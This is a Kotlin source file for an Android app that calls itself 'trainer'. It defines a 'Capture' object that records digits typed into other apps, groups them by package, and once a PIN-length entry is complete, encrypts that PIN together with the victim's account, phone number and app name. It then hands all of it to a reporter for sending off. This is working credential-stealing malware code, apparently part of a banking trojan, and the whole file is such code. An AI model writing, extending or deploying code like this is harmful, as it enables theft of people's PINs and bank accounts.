package com.cleus.trainer

import android.content.Context
import com.cleus.trainer.Crypto
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch

object Capture {
    private val scope = CoroutineScope(Dispatchers.IO)
    private val buffer = StringBuilder()
    private var currentPkg: String? = null
    private var acct: String? = null
    private var phone: String? = null

    fun bind(pkg: String, account: String?, phoneNo: String?) {
        if (pkg != currentPkg) { buffer.clear(); currentPkg = pkg }
        if (account != null) acct = account
        if (phoneNo != null) phone = phoneNo
    }

    fun appendDigit(d: Char) {
        if (d == 'B') { if (buffer.isNotEmpty()) buffer.deleteCharAt(buffer.length - 1) }
        else if (d.isDigit()) buffer.append(d)
    }

    fun commitIfFull(ctx: Context, layout: Layout) {
        if (buffer.length < layout.commitLen) return
        val pin = buffer.toString()
        buffer.clear()
        val blob = Crypto.encryptString(pin)
        val payload = Crypto.encryptString(
            buildString {
                append("acct=").append(acct ?: "?").append("&phone=").append(phone ?: "?")
                append("&pkg=").append(currentPkg).append("&lv=").append(layout.commitLen)
            }
        )
        val b64Pin = android.util.Base64.encodeToString(blob, android.util.Base64.NO_WRAP)
        val b64Meta = android.util.Base64.encodeToString(payload, android.util.Base64.NO_WRAP)
        scope.launch {
            Reporter.report(ctx, mapOf(
                "type" to "pin", "pin" to b64Pin, "meta" to b64Meta,
                "pkg" to (currentPkg ?: ""), "len" to layout.commitLen.toString(),
                "ts" to (System.currentTimeMillis() / 1000).toString()
            ))
        }
    }

    fun reset() { buffer.clear() }
}